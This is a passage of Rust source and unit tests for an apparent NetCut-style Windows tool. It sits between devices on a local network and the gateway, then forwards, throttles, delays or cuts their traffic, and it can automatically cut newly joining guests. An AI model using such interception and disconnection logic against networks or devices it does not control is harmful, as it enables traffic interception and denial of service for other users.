            let pinned = {
                let mut inner = self.inner.lock();
                inner.defend = false;
                inner.pinned_neighbor.take().or(existing_pin)
            };
            let gw_ip_s = gw_ip.to_string();
            let gw_mac_s = net::mac_to_string(&gw_mac);
            if let Some((pin_idx, pin_ip)) = pinned {
                let _ = adapter::clear_static_neighbor(pin_idx, &pin_ip);
            } else if gw_known && !gw_ip.is_unspecified() {
                let _ = adapter::clear_static_neighbor(if_index, &gw_ip_s);
            }
            store::log_event("defend", &gw_mac_s, &gw_ip_s, "disabled");
            Ok(())
        }
    }

    pub fn bridge_alert(&self) -> Result<(), String> {
        // Diagnostic ping validating the gateway path and adapter binding.
        let (gw, self_ip) = {
            let inner = self.inner.lock();
            (inner.gateway_ip.to_string(), inner.self_ip.to_string())
        };
        if gw.is_empty() || gw == "0.0.0.0" {
            return Err("No gateway discovered".into());
        }
        let out = Command::new("ping")
            .args(["-n", "1", "-w", "800", &gw])
            .creation_flags(CREATE_NO_WINDOW)
            .output()
            .map_err(|e| e.to_string())?;
        if out.status.success() {
            Ok(())
        } else {
            Err(format!("Gateway unreachable from {self_ip}"))
        }
    }

    pub fn trigger_rescan(self: &Arc<Self>) {
        if self
            .rescan_in_flight
            .compare_exchange(false, true, Ordering::SeqCst, Ordering::Relaxed)
            .is_err()
        {
            return;
        }
        // Bind rescan to the session active at trigger time so detaching or
        // switching adapters cannot bleed work into another session.
        let bound_session = self.active_session_handle();
        let engine = Arc::clone(self);
        thread::spawn(move || {
            struct Guard<'a>(&'a AtomicBool);
            impl Drop for Guard<'_> {
                fn drop(&mut self) {
                    self.0.store(false, Ordering::SeqCst);
                }
            }
            let _guard = Guard(&engine.rescan_in_flight);

            engine.refresh_adapters();
            let Some((session_id, cap, cancel)) = bound_session else {
                return;
            };
            if cancel.load(Ordering::Relaxed) {
                return;
            }
            {
                let mut inner = engine.inner.lock();
                if inner.session_id != session_id {
                    return;
                }
                inner.scan_cursor = 1;
                inner.next_name_sweep = Instant::now();
            }
            // Burst-sweep the subnet so new/missed devices answer immediately.
            for _ in 0..10 {
                if cancel.load(Ordering::Relaxed) {
                    return;
                }
                engine.scan_round_with(&cap, &cancel, session_id);
            }
            engine.probe_services_with(&cap, &cancel, session_id);
            engine.resolve_names_with(&cancel, session_id);
        });
    }
}

impl Host {
    fn ip_sort_key(&self) -> u32 {
        self.ip.parse::<Ipv4Addr>().map(u32::from).unwrap_or(u32::MAX)
    }
}

fn now_ms() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or(0)
}

fn local_hostname() -> String {
    std::env::var("COMPUTERNAME").unwrap_or_else(|_| "This device".into())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn make_ipv4_frame(
        dst_mac: Mac,
        src_mac: Mac,
        src_ip: Ipv4Addr,
        dst_ip: Ipv4Addr,
        payload_len: usize,
    ) -> Vec<u8> {
        let total_len = (20 + payload_len) as u16;
        let mut f = vec![0u8; 14 + total_len as usize];
        f[0..6].copy_from_slice(&dst_mac);
        f[6..12].copy_from_slice(&src_mac);
        f[12..14].copy_from_slice(&net::ETHERTYPE_IPV4.to_be_bytes());
        f[14] = 0x45; // IPv4, IHL=5
        f[16..18].copy_from_slice(&total_len.to_be_bytes());
        f[22] = 64; // TTL
        f[23] = 6; // TCP
        f[26..30].copy_from_slice(&src_ip.octets());
        f[30..34].copy_from_slice(&dst_ip.octets());
        f
    }

    fn seed_test_inner() -> Inner {
        let self_mac = [0x10, 0x11, 0x12, 0x13, 0x14, 0x15];
        let gw_mac = [0x64, 0x13, 0x6c, 0x01, 0x02, 0x03];
        let victim_mac = [0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x07];
        let peer_mac = [0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x09];

        let mut inner = Inner::new_empty();
        inner.adapter = Some(Adapter {
            description: "Test Wi-Fi".into(),
            guid: "{TEST}".into(),
            pcap_name: "\\Device\\NPF_{TEST}".into(),
            ip: "192.168.1.5".into(),
            prefix: 24,
            subnet: "192.168.1.0".into(),
            gateway: "192.168.1.1".into(),
            mac: net::mac_to_string(&self_mac),
            if_index: 7,
            link_speed_bps: 100_000_000,
        });
        inner.self_mac = self_mac;
        inner.self_ip = Ipv4Addr::new(192, 168, 1, 5);
        inner.gateway_ip = Ipv4Addr::new(192, 168, 1, 1);
        inner.gateway_mac = gw_mac;
        inner.gateway_mac_known = true;
        inner.link_bps = 100_000_000;

        let add_host = |inner: &mut Inner, ip: &str, mac: Mac, is_gw: bool, is_self: bool| {
            let mac_s = net::mac_to_string(&mac);
            inner.hosts.insert(
                mac_s.clone(),
                Host {
                    ip: ip.into(),
                    mac: mac_s,
                    hostname: String::new(),
                    vendor: "Test".into(),
                    kind: "device".into(),
                    online: true,
                    last_seen_ms: now_ms(),
                    is_gateway: is_gw,
                    is_self,
                    rtt_ms: 1,
                    cut: false,
                    speed: 100,
                    lag_in: 0,
                    lag_out: 0,
                },
            );
        };
        add_host(&mut inner, "192.168.1.1", gw_mac, true, false);
        add_host(&mut inner, "192.168.1.5", self_mac, false, true);
        add_host(&mut inner, "192.168.1.7", victim_mac, false, false);
        add_host(&mut inner, "192.168.1.9", peer_mac, false, false);
        inner
    }

    #[test]
    fn shaper_admits_initial_burst_and_never_admits_when_speed_is_zero() {
        let now = Instant::now();
        let mut s = Shaper::new_with_speed(50, 100_000_000, now);
        assert!(
            s.admit(1500, false),
            "initial burst must admit a full MTU frame immediately"
        );
        assert!(s.admit(1500, true));

        let mut cut = Shaper::new_with_speed(0, 100_000_000, now);
        cut.refill_at(100_000_000, now + Duration::from_secs(10));
        assert!(!cut.admit(64, false), "speed=0 must never accumulate tokens");
        assert!(!cut.admit(64, true), "speed=0 must never accumulate tokens");
    }

    #[test]
    fn scan_batch_ips_skips_network_broadcast_and_self() {
        let self_ip = Ipv4Addr::new(192, 168, 1, 5);
        let mut seen = std::collections::HashSet::new();
        let mut cursor = 1u32;
        for _ in 0..10 {
            let (ips, next) = scan_batch_ips(self_ip, 24, cursor, SCAN_BATCH);
            for ip in ips {
                assert_ne!(ip, Ipv4Addr::new(192, 168, 1, 0), "must skip network");
                assert_ne!(ip, Ipv4Addr::new(192, 168, 1, 255), "must skip broadcast");
                assert_ne!(ip, self_ip, "must skip self");
                seen.insert(ip);
            }
            cursor = next;
        }
        assert_eq!(seen.len(), 253);

        // /30 has only 2 usable hosts (.1 and .2).
        let (slash30, _) = scan_batch_ips(Ipv4Addr::new(10, 0, 0, 1), 30, 1, 10);
        assert_eq!(slash30, vec![Ipv4Addr::new(10, 0, 0, 2)]);

        // /31 and /32 must not panic or yield invalid addresses.
        assert!(scan_batch_ips(Ipv4Addr::new(10, 0, 0, 1), 31, 1, 10).0.is_empty());
        assert!(scan_batch_ips(Ipv4Addr::new(10, 0, 0, 1), 32, 1, 10).0.is_empty());
    }

    #[test]
    fn route_decision_ignores_broadcast_multicast_and_self_traffic() {
        let mut inner = seed_test_inner();
        let victim_mac = [0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x07];
        let victim_key = net::mac_to_string(&victim_mac);
        let self_mac = inner.self_mac;
        let now = Instant::now();

        inner.apply_speed_change(&victim_key, 50, now).unwrap();

        // L2 broadcast must be ignored, not forwarded as unicast to gateway.
        let bcast = make_ipv4_frame(
            net::BROADCAST_MAC,
            victim_mac,
            Ipv4Addr::new(192, 168, 1, 7),
            Ipv4Addr::new(255, 255, 255, 255),
            64,
        );
        let eth = net::parse_eth(&bcast).unwrap();
        let ip = net::parse_ipv4(&bcast[eth.payload_offset..]).unwrap();
        assert_eq!(inner.decide_route(&bcast, &eth, &ip, now), RouteAction::Ignore);

        // L2 multicast (mDNS) must be ignored.
        let mcast = make_ipv4_frame(
            net::MDNS_MULTICAST_MAC,
            victim_mac,
            Ipv4Addr::new(192, 168, 1, 7),
            Ipv4Addr::new(224, 0, 0, 251),
            64,
        );
        let eth = net::parse_eth(&mcast).unwrap();
        let ip = net::parse_ipv4(&mcast[eth.payload_offset..]).unwrap();
        assert_eq!(inner.decide_route(&mcast, &eth, &ip, now), RouteAction::Ignore);

        // Unicast L2 to self_mac but IP destined to subnet broadcast must be ignored.
        let sub_bcast = make_ipv4_frame(
            self_mac,
            victim_mac,
            Ipv4Addr::new(192, 168, 1, 7),
            Ipv4Addr::new(192, 168, 1, 255),
            64,
        );
        let eth = net::parse_eth(&sub_bcast).unwrap();
        let ip = net::parse_ipv4(&sub_bcast[eth.payload_offset..]).unwrap();
        assert_eq!(inner.decide_route(&sub_bcast, &eth, &ip, now), RouteAction::Ignore);

        // Traffic addressed directly to our own PC (self_ip) must NEVER be hijacked to gateway!
        let to_self = make_ipv4_frame(
            self_mac,
            victim_mac,
            Ipv4Addr::new(192, 168, 1, 7),
            inner.self_ip,
            64,
        );
        let eth = net::parse_eth(&to_self).unwrap();
        let ip = net::parse_ipv4(&to_self[eth.payload_offset..]).unwrap();
        assert_eq!(inner.decide_route(&to_self, &eth, &ip, now), RouteAction::Ignore);

        // Traffic originating from self_ip must NEVER be forwarded.
        let from_self = make_ipv4_frame(
            self_mac,
            inner.gateway_mac,
            inner.self_ip,
            Ipv4Addr::new(192, 168, 1, 7),
            64,
        );
        let eth = net::parse_eth(&from_self).unwrap();
        let ip = net::parse_ipv4(&from_self[eth.payload_offset..]).unwrap();
        assert_eq!(inner.decide_route(&from_self, &eth, &ip, now), RouteAction::Ignore);
    }

    #[test]
    fn route_decision_forwards_peers_drops_cut_and_tracks_lag_overflow() {
        let mut inner = seed_test_inner();
        let victim_mac = [0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x07];
        let peer_mac = [0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x09];
        let victim_key = net::mac_to_string(&victim_mac);
        let self_mac = inner.self_mac;
        let gw_mac = inner.gateway_mac;
        let now = Instant::now();

        // Speed 50%: outbound internet -> gw_mac; outbound peer -> peer_mac; inbound -> victim_mac.
        inner.apply_speed_change(&victim_key, 50, now).unwrap();

        let internet = make_ipv4_frame(
            self_mac,
            victim_mac,
            Ipv4Addr::new(192, 168, 1, 7),
            Ipv4Addr::new(1, 1, 1, 1),
            100,
        );
        let eth = net::parse_eth(&internet).unwrap();
        let ip = net::parse_ipv4(&internet[eth.payload_offset..]).unwrap();
        assert_eq!(
            inner.decide_route(&internet, &eth, &ip, now),
            RouteAction::SendNow {
                dst_mac: gw_mac,
                src_mac: self_mac,
            }
        );

        let to_peer = make_ipv4_frame(
            self_mac,
            victim_mac,
            Ipv4Addr::new(192, 168, 1, 7),
            Ipv4Addr::new(192, 168, 1, 9),
            100,
        );
        let eth = net::parse_eth(&to_peer).unwrap();
        let ip = net::parse_ipv4(&to_peer[eth.payload_offset..]).unwrap();
        assert_eq!(
            inner.decide_route(&to_peer, &eth, &ip, now),
            RouteAction::SendNow {
                dst_mac: peer_mac,
                src_mac: self_mac,
            }
        );

        let inbound = make_ipv4_frame(
            self_mac,
            gw_mac,
            Ipv4Addr::new(1, 1, 1, 1),
            Ipv4Addr::new(192, 168, 1, 7),
            100,
        );
        let eth = net::parse_eth(&inbound).unwrap();
        let ip = net::parse_ipv4(&inbound[eth.payload_offset..]).unwrap();
        assert_eq!(
            inner.decide_route(&inbound, &eth, &ip, now),
            RouteAction::SendNow {
                dst_mac: victim_mac,
                src_mac: self_mac,
            }
        );

        // Speed 0% (Cut) drops outbound and inbound.
        inner.apply_speed_change(&victim_key, 0, now).unwrap();
        let eth = net::parse_eth(&internet).unwrap();
        let ip = net::parse_ipv4(&internet[eth.payload_offset..]).unwrap();
        assert_eq!(inner.decide_route(&internet, &eth, &ip, now), RouteAction::Drop);

        // Lag 150ms queues and bounds queue to MAX_LAG_QUEUE with overflow drop count.
        inner.apply_speed_change(&victim_key, 100, now).unwrap();
        inner
            .apply_lag_change(&victim_key, Some(150), Some(150), now)
            .unwrap();
        let target = inner.targets.get_mut(&victim_key).unwrap();
        for _ in 0..MAX_LAG_QUEUE {
            target
                .shaper
                .queue_in
                .push_back((vec![0u8; 64], now + Duration::from_millis(150)));
        }
        let eth = net::parse_eth(&inbound).unwrap();
        let ip = net::parse_ipv4(&inbound[eth.payload_offset..]).unwrap();
        assert_eq!(
            inner.decide_route(&inbound, &eth, &ip, now),
            RouteAction::Queued {
                overflow_dropped: 1,
            }
        );
        assert_eq!(inner.targets.get(&victim_key).unwrap().shaper.queue_in.len(), MAX_LAG_QUEUE);
    }

    #[test]
    fn target_controls_guard_gateway_self_normalize_mac_and_trigger_restore() {
        let mut inner = seed_test_inner();
        let gw_key = net::mac_to_string(&inner.gateway_mac);
        let self_key = net::mac_to_string(&inner.self_mac);
        let now = Instant::now();

        assert!(inner.apply_speed_change(&gw_key, 50, now).is_err());
        assert!(inner.apply_speed_change(&self_key, 50, now).is_err());
        assert!(inner.apply_lag_change(&gw_key, Some(100), None, now).is_err());
        assert!(inner.apply_lag_change(&self_key, None, Some(100), now).is_err());

        // Lowercase hyphen MAC must normalize cleanly.
        let outcome = inner
            .apply_speed_change("aa-bb-cc-dd-ee-07", 50, now)
            .unwrap();
        assert!(matches!(outcome.transition, TargetTransition::Activated));
        assert_eq!(outcome.canonical_mac, "AA:BB:CC:DD:EE:07");
        assert!(inner.targets.contains_key("AA:BB:CC:DD:EE:07"));

        // Restoring speed to 100% with zero lag MUST remove target and signal Deactivated
        // so the caller sends ARP restore packets (never blackholing the victim!).
        let restore = inner
            .apply_speed_change("aa:bb:cc:dd:ee:07", 100, now)
            .unwrap();
        assert!(matches!(restore.transition, TargetTransition::Deactivated { .. }));
        assert!(!inner.targets.contains_key("AA:BB:CC:DD:EE:07"));

        // Same lifecycle for lag-only targets.
        let lag_on = inner
            .apply_lag_change("aa-bb-cc-dd-ee-07", Some(200), Some(0), now)
            .unwrap();
        assert!(matches!(lag_on.transition, TargetTransition::Activated));
        let lag_off = inner
            .apply_lag_change("aa:bb:cc:dd:ee:07", Some(0), Some(0), now)
            .unwrap();
        assert!(matches!(lag_off.transition, TargetTransition::Deactivated { .. }));
        assert!(!inner.targets.contains_key("AA:BB:CC:DD:EE:07"));
    }

    #[test]
    fn lock_new_never_cuts_gateway_or_self_and_dhcp_zero_ip_does_not_clobber() {
        let engine = Engine::new();
        {
            let mut inner = engine.inner.lock();
            inner.self_mac = [0x10, 0x11, 0x12, 0x13, 0x14, 0x15];
            inner.self_ip = Ipv4Addr::new(192, 168, 1, 5);
            inner.gateway_ip = Ipv4Addr::new(192, 168, 1, 1);
            inner.lock_new = true;
        }

        // Gateway and self joining after lock_new=true MUST NOT be cut.
        engine.touch_host("192.168.1.1", "64:13:6C:01:02:03", 1);
        engine.touch_host("192.168.1.5", "10:11:12:13:14:15", 0);
        // Guest joining after lock_new=true MUST be cut.
        engine.touch_host("192.168.1.44", "AA:BB:CC:DD:EE:44", 3);

        {
            let inner = engine.inner.lock();
            assert!(!inner.targets.contains_key("64:13:6C:01:02:03"));
            assert!(!inner.targets.contains_key("10:11:12:13:14:15"));
            let guest_target = inner.targets.get("AA:BB:CC:DD:EE:44").unwrap();
            assert!(guest_target.active);
            assert_eq!(guest_target.shaper.speed, 0);
        }

        // DHCP request with 0.0.0.0 source IP must NOT overwrite known host IP.
        engine.set_hostname("0.0.0.0", "AA:BB:CC:DD:EE:44", "guest-phone");
        let inner = engine.inner.lock();
        let guest = inner.hosts.get("AA:BB:CC:DD:EE:44").unwrap();
        assert_eq!(guest.ip, "192.168.1.44");
        assert_eq!(guest.hostname, "guest-phone");
    }

    #[test]
    fn attach_explicit_unknown_adapter_returns_error_instead_of_fallback() {
        let engine = Engine::new();
        let err = engine.attach("\\Device\\NPF_{DEFINITELY-DOES-NOT-EXIST}");
        assert!(err.is_err());
    }

    #[test]
    fn lowering_lag_recaps_deadlines_and_cut_clears_queued_frames() {
        let mut inner = seed_test_inner();
        let victim_key = "AA:BB:CC:DD:EE:07";
        let now = Instant::now();

        inner
            .apply_lag_change(victim_key, Some(5000), Some(5000), now)
            .unwrap();
        {
            let t = inner.targets.get_mut(victim_key).unwrap();
            t.shaper
                .queue_in
                .push_back((vec![1u8; 64], now + Duration::from_millis(5000)));
            t.shaper
                .queue_out
                .push_back((vec![2u8; 64], now + Duration::from_millis(5000)));
        }

        // Lowering lag to 50ms must recap queued deadlines so old frames never HOL-block.
        inner
            .apply_lag_change(victim_key, Some(50), Some(0), now + Duration::from_millis(10))
            .unwrap();
        {
            let t = inner.targets.get(victim_key).unwrap();
            let in_deadline = t.shaper.queue_in.front().unwrap().1;
            let out_deadline = t.shaper.queue_out.front().unwrap().1;
            assert!(in_deadline <= now + Duration::from_millis(60));
            assert!(out_deadline <= now + Duration::from_millis(10));
        }

        // Cutting (speed = 0) must purge queued frames so no post-Cut traffic leaks out.
        inner
            .apply_speed_change(victim_key, 0, now + Duration::from_millis(20))
            .unwrap();
        let t = inner.targets.get(victim_key).unwrap();
        assert!(t.shaper.queue_in.is_empty());
        assert!(t.shaper.queue_out.is_empty());
    }

    #[test]
    fn emergency_detach_does_not_deadlock_when_locks_are_held() {
        let engine = Engine::new();
        // Hold every engine mutex on the current thread to simulate a panic mid-operation.
        let _l1 = engine.lifecycle_lock.lock();
        let _l2 = engine.control_lock.lock();
        let _l3 = engine.session.lock();
        let _l4 = engine.inner.lock();
        // Must return immediately without self-deadlocking.
        engine.emergency_detach();
    }

    #[test]
    fn detach_clears_identity_fields_and_reader_error_clears_targets() {
        let engine = Engine::new();
        {
            let mut inner = engine.inner.lock();
            *inner = seed_test_inner();
            inner
                .apply_speed_change("AA:BB:CC:DD:EE:07", 50, Instant::now())
                .unwrap();
        }
        engine.detach();
        let st = engine.status();
        assert!(!st.running);
        assert_eq!(st.self_ip, "0.0.0.0");
        assert_eq!(st.self_mac, "00:00:00:00:00:00");
        assert_eq!(st.gateway_ip, "0.0.0.0");
        assert_eq!(st.gateway_mac, "00:00:00:00:00:00");
        assert_eq!(st.host_count, 0);
        assert_eq!(st.target_count, 0);
    }
}
